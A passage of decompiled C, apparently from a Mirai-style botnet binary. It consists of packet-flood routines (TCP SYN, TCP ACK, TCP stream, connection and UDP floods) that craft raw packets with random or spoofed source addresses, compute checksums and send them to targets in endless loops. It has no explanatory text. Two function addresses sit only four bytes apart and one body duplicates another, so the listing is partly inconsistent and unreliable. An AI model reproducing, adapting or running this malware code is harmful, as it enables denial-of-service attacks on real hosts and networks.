          *(undefined4 *)((long)__buf + 0x28) = uVar17;
          if (cVar6 != '\0') {
            rand_str((long)__buf + 0x34,uVar13);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar12 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar12;
          *(undefined2 *)((long)__buf + 0x22) = 0;
          uVar12 = checksum_generic((long)__buf + 0x18,0x14);
          *(undefined2 *)((long)__buf + 0x22) = uVar12;
          *(undefined2 *)((long)__buf + 0x32) = 0;
          uVar12 = checksum_tcpudp((long)__buf + 0x18,(long)__buf + 0x2c,
                                   *(undefined2 *)((long)__buf + 0x30),uVar13 + 8);
          *(undefined2 *)((long)__buf + 0x32) = uVar12;
          __addr = (sockaddr *)(param_2 + (long)local_4 * 0x18);
          *(undefined4 *)(__addr->sa_data + 2) = *(undefined4 *)((long)__buf + 0x10);
          *(undefined4 *)(param_2 + (long)local_4 * 0x18) = 2;
          sendto(__fd,__buf,(long)(int)uVar13 + 0x34,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_socket @ 00401e60 ----

void attack_socket(undefined8 param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  int iVar3;
  ulong uVar4;
  void *__buf;
  uint *puVar5;
  int *piVar6;
  time_t tVar7;
  ssize_t sVar8;
  int iVar9;
  size_t __size;
  int local_2f88 [2];
  sockaddr local_2f80;
  timeval local_2f70;
  fd_set fStack_2f60;
  uint local_2ee0 [3000];
  
  uVar4 = attack_get_opt_int(param_3,param_4,0,0x200);
  __size = uVar4 & 0xffff;
  uVar1 = attack_get_opt_int(param_3,param_4,7,0xffff);
  __buf = malloc(__size);
  local_2f80.sa_data._0_2_ = (ushort)(uVar1 >> 8) & 0xff | (ushort)((uVar1 & 0xff00ff) << 8);
  local_2f80.sa_family = 2;
  local_2f80.sa_data._2_4_ = *(undefined4 *)(param_2 + 0x10);
  thunk_FUN_00400290(__buf,0,__size);
  iVar9 = 1000;
  puVar5 = local_2ee0;
  do {
    *puVar5 = 0xffffffff;
    puVar5[1] = 0;
    iVar9 = iVar9 + -1;
    puVar5[2] = 0;
    puVar5 = puVar5 + 3;
  } while (iVar9 != 0);
  do {
    iVar9 = 1000;
    local_2f88[0] = 0;
    local_2f88[1] = 4;
    puVar5 = local_2ee0;
    do {
      uVar1 = puVar5[1];
      if (uVar1 == 1) {
        thunk_FUN_00400290(&fStack_2f60,0,0x80);
        uVar1 = *puVar5;
        fStack_2f60.fds_bits[(int)uVar1 / 0x40] = 1L << ((ulong)uVar1 & 0x3f);
        local_2f70.tv_sec = 0;
        local_2f70.tv_usec = 10;
        iVar3 = select(uVar1 + 1,(fd_set *)0x0,&fStack_2f60,(fd_set *)0x0,&local_2f70);
        if (iVar3 == 1) {
          getsockopt(uVar1,1,4,local_2f88,(socklen_t *)(local_2f88 + 1));
          if (local_2f88[0] == 0) {
            puVar5[1] = 2;
          }
          else {
LAB_00402064:
            close(uVar1);
            puVar5[1] = 0;
            puVar5[2] = 0;
          }
        }
        else {
          if (iVar3 == -1) {
            close(uVar1);
            puVar5[1] = 0;
            puVar5[2] = 0;
          }
          uVar2 = puVar5[2];
          tVar7 = time((time_t *)0x0);
          if ((long)(ulong)(uVar2 + 5) < tVar7) goto LAB_00402064;
        }
      }
      else if (uVar1 == 2) {
        if ((int)__size == 1) {
          iVar3 = rand();
          __size = (size_t)(iVar3 % 400 + 500U & 0xffff);
        }
        rand_str(__buf,__size);
        uVar1 = *puVar5;
        sVar8 = send(uVar1,__buf,__size,0x4000);
        if ((sVar8 == -1) && (piVar6 = __errno_location(), *piVar6 != 0xb)) goto LAB_00402064;
      }
      else if (uVar1 == 0) {
        uVar1 = socket(2,1,0);
        *puVar5 = uVar1;
        if (uVar1 != 0xffffffff) {
          uVar2 = fcntl(uVar1,3,0);
          fcntl(uVar1,4,(ulong)(uVar2 | 0x800));
          piVar6 = __errno_location();
          *piVar6 = 0;
          iVar3 = connect(uVar1,&local_2f80,0x10);
          if ((iVar3 == -1) && (*piVar6 == 0x73)) {
            puVar5[1] = 1;
            tVar7 = time((time_t *)0x0);
            puVar5[2] = (uint)tVar7;
          }
          else {
            close(uVar1);
            puVar5[2] = 0;
          }
        }
      }
      puVar5 = puVar5 + 3;
      iVar9 = iVar9 + -1;
    } while (iVar9 != 0);
  } while( true );
}

// ---- attack_tcp_syn @ 00402110 ----

int attack_tcp_syn(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  undefined1 uVar2;
  undefined1 uVar3;
  char cVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  undefined2 uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int __fd;
  int iVar18;
  uint uVar19;
  undefined4 uVar20;
  uint uVar21;
  void *pvVar22;
  long lVar23;
  undefined1 *puVar24;
  sockaddr *__addr;
  void *__buf;
  int local_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar22 = calloc(param_1 & 0xff,8);
  uVar2 = attack_get_opt_int(param_3,param_4,2,0);
  uVar5 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar3 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar4 = attack_get_opt_int(param_3,param_4,5,1);
  uVar6 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  uVar8 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar9 = attack_get_opt_int(param_3,param_4,0xc,0);
  uVar10 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar12 = attack_get_opt_int(param_3,param_4,0xf,1);
  uVar13 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_4 = 1;
    iVar18 = setsockopt(__fd,0,3,&local_4,4);
    if (iVar18 != -1) {
      iVar18 = 0;
      while (iVar18 < (int)uVar1) {
        local_4 = iVar18;
        puVar24 = (undefined1 *)calloc(0x80,1);
        puVar24[8] = uVar3;
        *(undefined1 **)((long)pvVar22 + (long)iVar18 * 8) = puVar24;
        *puVar24 = 0x45;
        puVar24[1] = uVar2;
        *(undefined2 *)(puVar24 + 2) = 0x3c00;
        *(ushort *)(puVar24 + 4) = uVar5 >> 8 | uVar5 << 8;
        if (cVar4 != '\0') {
          *(undefined2 *)(puVar24 + 6) = 0x40;
        }
        puVar24[9] = 6;
        uVar20 = *(undefined4 *)(param_2 + (long)iVar18 * 0x18 + 0x10);
        *(int *)(puVar24 + 0xc) = iVar17;
        *(undefined4 *)(puVar24 + 0x10) = uVar20;
        *(ushort *)(puVar24 + 0x14) = uVar6 >> 8 | uVar6 << 8;
        *(ushort *)(puVar24 + 0x16) = uVar7 >> 8 | uVar7 << 8;
        *(uint *)(puVar24 + 0x18) = uVar15 >> 8 & 0xff | (uVar15 & 0xff) << 8;
        *(ushort *)(puVar24 + 0x20) =
             (uVar13 & 1) << 8 | 0xa0 | (uVar12 & 1) << 9 | (uVar11 & 1) << 10 | (uVar10 & 1) << 0xb
             | (uVar9 & 1) << 0xc | (uVar8 & 1) << 0xd | *(ushort *)(puVar24 + 0x20) & 0xc00f;
        *(undefined2 *)(puVar24 + 0x28) = 0x402;
        uVar21 = rand_next();
        uVar21 = (uVar21 & 0xf) + 0x578;
        *(ushort *)(puVar24 + 0x2a) = (ushort)(uVar21 >> 8) | (ushort)((uVar21 & 0xff00ff) << 8);
        *(undefined4 *)(puVar24 + 0x2c) = 0xa080204;
        uVar20 = rand_next();
        *(undefined4 *)(puVar24 + 0x30) = uVar20;
        *(undefined8 *)(puVar24 + 0x34) = 0x603030100000000;
        iVar18 = local_4 + 1;
      }
      do {
        for (local_4 = 0; local_4 < (int)uVar1; local_4 = local_4 + 1) {
          __buf = *(void **)((long)pvVar22 + (long)local_4 * 8);
          lVar23 = param_2 + (long)local_4 * 0x18;
          if (*(byte *)(lVar23 + 0x14) < 0x20) {
            uVar21 = *(uint *)(lVar23 + 0x10);
            uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
            uVar19 = rand_next();
            uVar21 = (uVar19 >> (ulong)(*(byte *)(param_2 + (long)local_4 * 0x18 + 0x14) & 0x1f)) +
                     (uVar21 >> 0x10 | uVar21 << 0x10);
            uVar21 = (uVar21 & 0xff00ff00) >> 8 | (uVar21 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar21 >> 0x10 | uVar21 << 0x10;
          }
          if (iVar17 == -1) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar20;
          }
          if (uVar5 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar14;
          }
          if (uVar6 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar14;
          }
          if (uVar7 == 0xffff) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar14;
          }
          if (uVar15 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar20;
          }
          if (iVar16 == 0xffff) {
            uVar20 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar20;
          }
          if ((uVar8 & 0xff) != 0) {
            uVar14 = rand_next();
            *(undefined2 *)((long)__buf + 0x26) = uVar14;
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar14 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar14;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar14 = checksum_tcpudp(__buf,(long)__buf + 0x14,0x2800,0x28);
          *(undefined2 *)((long)__buf + 0x24) = uVar14;
          __addr = (sockaddr *)(param_2 + (long)local_4 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,0x3c,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_tcp_ack @ 004025c8 ----

int attack_tcp_ack(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  undefined2 uVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int __fd;
  int iVar21;
  uint uVar22;
  undefined4 uVar23;
  void *pvVar24;
  long lVar25;
  undefined1 *puVar26;
  sockaddr *__addr;
  void *__buf;
  ushort local_38;
  int local_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar24 = calloc(param_1 & 0xff,8);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar17 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar18 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar6 = attack_get_opt_int(param_3,param_4,1);
  iVar20 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_4 = 1;
    iVar21 = setsockopt(__fd,0,3,&local_4,4);
    if (iVar21 != -1) {
      iVar21 = 0;
      while( true ) {
        if ((int)uVar1 <= iVar21) break;
        local_4 = iVar21;
        puVar26 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((long)pvVar24 + (long)iVar21 * 8) = puVar26;
        *puVar26 = 0x45;
        puVar26[1] = uVar3;
        *(ushort *)(puVar26 + 2) =
             (ushort)(iVar19 + 0x28U >> 8) & 0xff | (ushort)((iVar19 + 0x28U & 0xff00ff) << 8);
        *(ushort *)(puVar26 + 4) = uVar7 >> 8 | uVar7 << 8;
        puVar26[8] = uVar4;
        if (cVar5 != '\0') {
          *(undefined2 *)(puVar26 + 6) = 0x40;
        }
        puVar26[9] = 6;
        uVar23 = *(undefined4 *)(param_2 + (long)iVar21 * 0x18 + 0x10);
        *(int *)(puVar26 + 0xc) = iVar20;
        *(undefined4 *)(puVar26 + 0x10) = uVar23;
        *(ushort *)(puVar26 + 0x14) = uVar8 >> 8 | uVar8 << 8;
        *(ushort *)(puVar26 + 0x16) = uVar9 >> 8 | uVar9 << 8;
        *(uint *)(puVar26 + 0x18) = uVar17 >> 8 & 0xff | (uVar17 & 0xff) << 8;
        *(ushort *)(puVar26 + 0x20) =
             (uVar15 & 1) << 8 | 0x50 | (uVar14 & 1) << 9 | (uVar13 & 1) << 10 | (uVar12 & 1) << 0xb
             | (uVar11 & 1) << 0xc | (uVar10 & 1) << 0xd | *(ushort *)(puVar26 + 0x20) & 0xc00f;
        uVar16 = rand_next();
        *(undefined2 *)(puVar26 + 0x22) = uVar16;
        if ((uVar12 & 0xff) != 0) {
          *(ushort *)(puVar26 + 0x20) = *(ushort *)(puVar26 + 0x20) | 0x800;
        }
        rand_str(puVar26 + 0x28,iVar19);
        iVar21 = local_4 + 1;
      }
      local_38 = (ushort)(iVar19 + 0x14);
      do {
        for (local_4 = 0; local_4 < (int)uVar1; local_4 = local_4 + 1) {
          __buf = *(void **)((long)pvVar24 + (long)local_4 * 8);
          lVar25 = param_2 + (long)local_4 * 0x18;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar2 = *(uint *)(lVar25 + 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            uVar22 = rand_next();
            uVar2 = (uVar22 >> (ulong)(*(byte *)(param_2 + (long)local_4 * 0x18 + 0x14) & 0x1f)) +
                    (uVar2 >> 0x10 | uVar2 << 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar2 >> 0x10 | uVar2 << 0x10;
          }
          if (iVar20 == -1) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar23;
          }
          if (uVar7 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar16;
          }
          if (uVar8 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar16;
          }
          if (uVar9 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar16;
          }
          if (uVar17 == 0xffff) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar23;
          }
          if (iVar18 == 0xffff) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar23;
          }
          if (cVar6 != '\0') {
            rand_str((long)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar16;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar16 = checksum_tcpudp(__buf,(long)__buf + 0x14,local_38 >> 8 | local_38 << 8,
                                   iVar19 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + (long)local_4 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_tcpstream @ 00402adc ----

int attack_tcpstream(ulong param_1,long param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined1 uVar3;
  undefined1 uVar4;
  char cVar5;
  char cVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  ushort uVar10;
  ushort uVar11;
  ushort uVar12;
  ushort uVar13;
  ushort uVar14;
  ushort uVar15;
  undefined2 uVar16;
  uint uVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int __fd;
  int iVar21;
  uint uVar22;
  undefined4 uVar23;
  void *pvVar24;
  long lVar25;
  undefined1 *puVar26;
  sockaddr *__addr;
  void *__buf;
  ushort uStack_38;
  int iStack_4;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar24 = calloc(param_1 & 0xff,8);
  uVar3 = attack_get_opt_int(param_3,param_4,2,0);
  uVar7 = attack_get_opt_int(param_3,param_4,3,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar5 = attack_get_opt_int(param_3,param_4,5,0);
  uVar8 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar9 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar17 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar18 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,0xb,0);
  uVar11 = attack_get_opt_int(param_3,param_4,0xc,1);
  uVar12 = attack_get_opt_int(param_3,param_4,0xd,0);
  uVar13 = attack_get_opt_int(param_3,param_4,0xe,0);
  uVar14 = attack_get_opt_int(param_3,param_4,0xf,0);
  uVar15 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar19 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar6 = attack_get_opt_int(param_3,param_4,1);
  iVar20 = attack_get_opt_ip(param_3,param_4,0x19,*(undefined4 *)PTR_LOCAL_ADDR_0049fd30);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    iStack_4 = 1;
    iVar21 = setsockopt(__fd,0,3,&iStack_4,4);
    if (iVar21 != -1) {
      iVar21 = 0;
      while( true ) {
        if ((int)uVar1 <= iVar21) break;
        iStack_4 = iVar21;
        puVar26 = (undefined1 *)calloc(0x5e6,1);
        *(undefined1 **)((long)pvVar24 + (long)iVar21 * 8) = puVar26;
        *puVar26 = 0x45;
        puVar26[1] = uVar3;
        *(ushort *)(puVar26 + 2) =
             (ushort)(iVar19 + 0x28U >> 8) & 0xff | (ushort)((iVar19 + 0x28U & 0xff00ff) << 8);
        *(ushort *)(puVar26 + 4) = uVar7 >> 8 | uVar7 << 8;
        puVar26[8] = uVar4;
        if (cVar5 != '\0') {
          *(undefined2 *)(puVar26 + 6) = 0x40;
        }
        puVar26[9] = 6;
        uVar23 = *(undefined4 *)(param_2 + (long)iVar21 * 0x18 + 0x10);
        *(int *)(puVar26 + 0xc) = iVar20;
        *(undefined4 *)(puVar26 + 0x10) = uVar23;
        *(ushort *)(puVar26 + 0x14) = uVar8 >> 8 | uVar8 << 8;
        *(ushort *)(puVar26 + 0x16) = uVar9 >> 8 | uVar9 << 8;
        *(uint *)(puVar26 + 0x18) = uVar17 >> 8 & 0xff | (uVar17 & 0xff) << 8;
        *(ushort *)(puVar26 + 0x20) =
             (uVar15 & 1) << 8 | 0x50 | (uVar14 & 1) << 9 | (uVar13 & 1) << 10 | (uVar12 & 1) << 0xb
             | (uVar11 & 1) << 0xc | (uVar10 & 1) << 0xd | *(ushort *)(puVar26 + 0x20) & 0xc00f;
        uVar16 = rand_next();
        *(undefined2 *)(puVar26 + 0x22) = uVar16;
        if ((uVar12 & 0xff) != 0) {
          *(ushort *)(puVar26 + 0x20) = *(ushort *)(puVar26 + 0x20) | 0x800;
        }
        rand_str(puVar26 + 0x28,iVar19);
        iVar21 = iStack_4 + 1;
      }
      uStack_38 = (ushort)(iVar19 + 0x14);
      do {
        for (iStack_4 = 0; iStack_4 < (int)uVar1; iStack_4 = iStack_4 + 1) {
          __buf = *(void **)((long)pvVar24 + (long)iStack_4 * 8);
          lVar25 = param_2 + (long)iStack_4 * 0x18;
          if (*(byte *)(lVar25 + 0x14) < 0x20) {
            uVar2 = *(uint *)(lVar25 + 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            uVar22 = rand_next();
            uVar2 = (uVar22 >> (ulong)(*(byte *)(param_2 + (long)iStack_4 * 0x18 + 0x14) & 0x1f)) +
                    (uVar2 >> 0x10 | uVar2 << 0x10);
            uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
            *(uint *)((long)__buf + 0x10) = uVar2 >> 0x10 | uVar2 << 0x10;
          }
          if (iVar20 == -1) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0xc) = uVar23;
          }
          if (uVar7 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 4) = uVar16;
          }
          if (uVar8 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 0x14) = uVar16;
          }
          if (uVar9 == 0xffff) {
            uVar16 = rand_next();
            *(undefined2 *)((long)__buf + 0x16) = uVar16;
          }
          if (uVar17 == 0xffff) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0x18) = uVar23;
          }
          if (iVar18 == 0xffff) {
            uVar23 = rand_next();
            *(undefined4 *)((long)__buf + 0x1c) = uVar23;
          }
          if (cVar6 != '\0') {
            rand_str((long)__buf + 0x28,iVar19);
          }
          *(undefined2 *)((long)__buf + 10) = 0;
          uVar16 = checksum_generic(__buf,0x14);
          *(undefined2 *)((long)__buf + 10) = uVar16;
          *(undefined2 *)((long)__buf + 0x24) = 0;
          uVar16 = checksum_tcpudp(__buf,(long)__buf + 0x14,uStack_38 >> 8 | uStack_38 << 8,
                                   iVar19 + 0x14);
          *(undefined2 *)((long)__buf + 0x24) = uVar16;
          __addr = (sockaddr *)(param_2 + (long)iStack_4 * 0x18);
          *(undefined2 *)__addr->sa_data = *(undefined2 *)((long)__buf + 0x16);
          sendto(__fd,__buf,(long)iVar19 + 0x28,0x4000,__addr,0x10);
        }
      } while( true );
    }
    __fd = close(__fd);
  }
  return __fd;
}

// ---- attack_udprand @ 00402ae0 ----

void attack_udprand(ulong param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  undefined2 uVar5;
  uint uVar6;
  int __fd;
  uint uVar7;
  uint uVar8;
  char cVar3;
  ushort uVar4;
  void *pvVar9;
  ulong uVar10;
  undefined1 *__buf;
  long lVar11;
  size_t __n;
  sockaddr local_10;
  
  uVar1 = (uint)param_1 & 0xff;
  pvVar9 = calloc(param_1 & 0xff,4);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar4 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar10 = attack_get_opt_int(param_3,param_4,0,0x400);
  cVar3 = attack_get_opt_int(param_3,param_4,1);
  local_10.sa_family = 0;
  local_10.sa_data[0] = '\0';
  local_10.sa_data[1] = '\0';
  local_10.sa_data[2] = '\0';
  local_10.sa_data[3] = '\0';
  local_10.sa_data[4] = '\0';
  local_10.sa_data[5] = '\0';
  local_10.sa_data[6] = '\0';
  local_10.sa_data[7] = '\0';
  local_10.sa_data[8] = '\0';
  local_10.sa_data[9] = '\0';
  local_10.sa_data[10] = '\0';
  local_10.sa_data[0xb] = '\0';
  local_10.sa_data[0xc] = '\0';
  local_10.sa_data[0xd] = '\0';
  if (uVar4 == 0xffff) {
    uVar4 = rand_next();
  }
  else {
    uVar4 = uVar4 >> 8 | uVar4 << 8;
  }
  uVar2 = (uVar6 & 0xffff) >> 8 | (uVar6 & 0xff) << 8;
  lVar11 = 0;
  uVar8 = uVar2;
  while( true ) {
    if ((int)uVar1 <= (int)lVar11) {
      if (cVar3 == '\0') {
        __n = 0x32;
        __buf = &DAT_00462e60;
      }
      else {
        __n = uVar10 & 0xffff;
        uVar6 = (uint)uVar10 & 0xffff;
        __buf = (undefined1 *)malloc((ulong)(uVar6 + 1));
        rand_str(__buf,uVar6);
      }
      do {
        for (lVar11 = 0; (int)lVar11 < (int)uVar1; lVar11 = lVar11 + 1) {
          send(*(int *)((long)pvVar9 + lVar11 * 4),__buf,__n,0x4000);
        }
      } while( true );
    }
    if ((uVar6 & 0xffff) == 0xffff) {
      uVar5 = rand_next(uVar8);
    }
    else {
      uVar5 = (undefined2)uVar2;
    }
    *(undefined2 *)param_2->sa_data = uVar5;
    __fd = socket(2,2,0);
    *(int *)((long)pvVar9 + lVar11 * 4) = __fd;
    if (__fd == -1) break;
    local_10.sa_data._0_2_ = uVar4;
    local_10.sa_family = 2;
    local_10.sa_data._2_4_ = 0;
    bind(__fd,&local_10,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar8._0_2_ = param_2[1].sa_family;
      uVar8._2_1_ = param_2[1].sa_data[0];
      uVar8._3_1_ = param_2[1].sa_data[1];
      uVar8 = (uVar8 & 0xff00ff00) >> 8 | (uVar8 & 0xff00ff) << 8;
      uVar7 = rand_next();
      uVar8 = (uVar7 >> (ulong)((byte)param_2[1].sa_data[2] & 0x1f)) +
              (uVar8 >> 0x10 | uVar8 << 0x10);
      uVar8 = (uVar8 & 0xff00ff00) >> 8 | (uVar8 & 0xff00ff) << 8;
      *(uint *)(param_2->sa_data + 2) = uVar8 >> 0x10 | uVar8 << 0x10;
    }
    lVar11 = lVar11 + 1;
    uVar8 = connect(__fd,param_2,0x10);
    param_2 = (sockaddr *)(param_2[1].sa_data + 6);
  }
  return;
}

// ---- attack_udphex @ 00402ce4 ----

void attack_udphex(ulong param_1,sockaddr *param_2,undefined1 param_3,undefined8 param_4)

{
  uint uVar1;
  uint uVar2;
  int *piVar3;
  undefined8 *puVar4;
  char cVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  int __fd;
  uint uVar10;
  undefined8 *puVar11;
  int *piVar12;
  int *piVar13;
  undefined8 *puVar14;
  long lVar15;
  void *pvVar16;
  sockaddr local_10;
  
  uVar1 = (uint)param_1 & 0xff;
  puVar11 = (undefined8 *)calloc(param_1 & 0xff,8);
  piVar12 = (int *)calloc(param_1 & 0xff,4);
  uVar6 = attack_get_opt_int(param_3,param_4,7,0xffff);
  uVar7 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar8 = attack_get_opt_int(param_3,param_4,0,0x5b2);
  cVar5 = attack_get_opt_int(param_3,param_4,1);
  local_10.sa_family = 0;
  local_10.sa_data[0] = '\0';
  local_10.sa_data[1] = '\0';
  local_10.sa_data[2] = '\0';
  local_10.sa_data[3] = '\0';
  local_10.sa_data[4] = '\0';
  local_10.sa_data[5] = '\0';
  local_10.sa_data[6] = '\0';
  local_10.sa_data[7] = '\0';
  local_10.sa_data[8] = '\0';
  local_10.sa_data[9] = '\0';
  local_10.sa_data[10] = '\0';
  local_10.sa_data[0xb] = '\0';
  local_10.sa_data[0xc] = '\0';
  local_10.sa_data[0xd] = '\0';
  if (uVar7 == 0xffff) {
    uVar7 = rand_next();
  }
  else {
    uVar7 = uVar7 >> 8 | uVar7 << 8;
  }
  lVar15 = 0;
  while( true ) {
    if ((int)uVar1 <= (int)lVar15) {
      piVar3 = piVar12;
      puVar4 = puVar11;
      do {
        do {
          puVar14 = puVar4;
          piVar13 = piVar3;
          piVar3 = piVar12;
          puVar4 = puVar11;
        } while (piVar13 == piVar12 + uVar1);
        pvVar16 = (void *)*puVar14;
        if (cVar5 != '\0') {
          rand_str(pvVar16,uVar8);
        }
        send(*piVar13,pvVar16,(ulong)uVar8,0x4000);
        piVar3 = piVar13 + 1;
        puVar4 = puVar14 + 1;
      } while( true );
    }
    rand();
    pvVar16 = calloc(0xffff,1);
    puVar11[lVar15] = pvVar16;
    uVar9 = uVar6 >> 8 | uVar6 << 8;
    if (uVar6 == 0xffff) {
      uVar9 = rand_next();
    }
    *(ushort *)param_2->sa_data = uVar9;
    __fd = socket(2,2,0);
    piVar12[lVar15] = __fd;
    if (__fd == -1) break;
    local_10.sa_data._0_2_ = uVar7;
    local_10.sa_family = 2;
    local_10.sa_data._2_4_ = 0;
    bind(__fd,&local_10,0x10);
    if ((byte)param_2[1].sa_data[2] < 0x20) {
      uVar2._0_2_ = param_2[1].sa_family;
      uVar2._2_1_ = param_2[1].sa_data[0];
      uVar2._3_1_ = param_2[1].sa_data[1];
      uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
      uVar10 = rand_next();
      uVar2 = (uVar10 >> (ulong)((byte)param_2[1].sa_data[2] & 0x1f)) +
              (uVar2 >> 0x10 | uVar2 << 0x10);
      uVar2 = (uVar2 & 0xff00ff00) >> 8 | (uVar2 & 0xff00ff) << 8;
      *(uint *)(param_2->sa_data + 2) = uVar2 >> 0x10 | uVar2 << 0x10;
    }
    lVar15 = lVar15 + 1;
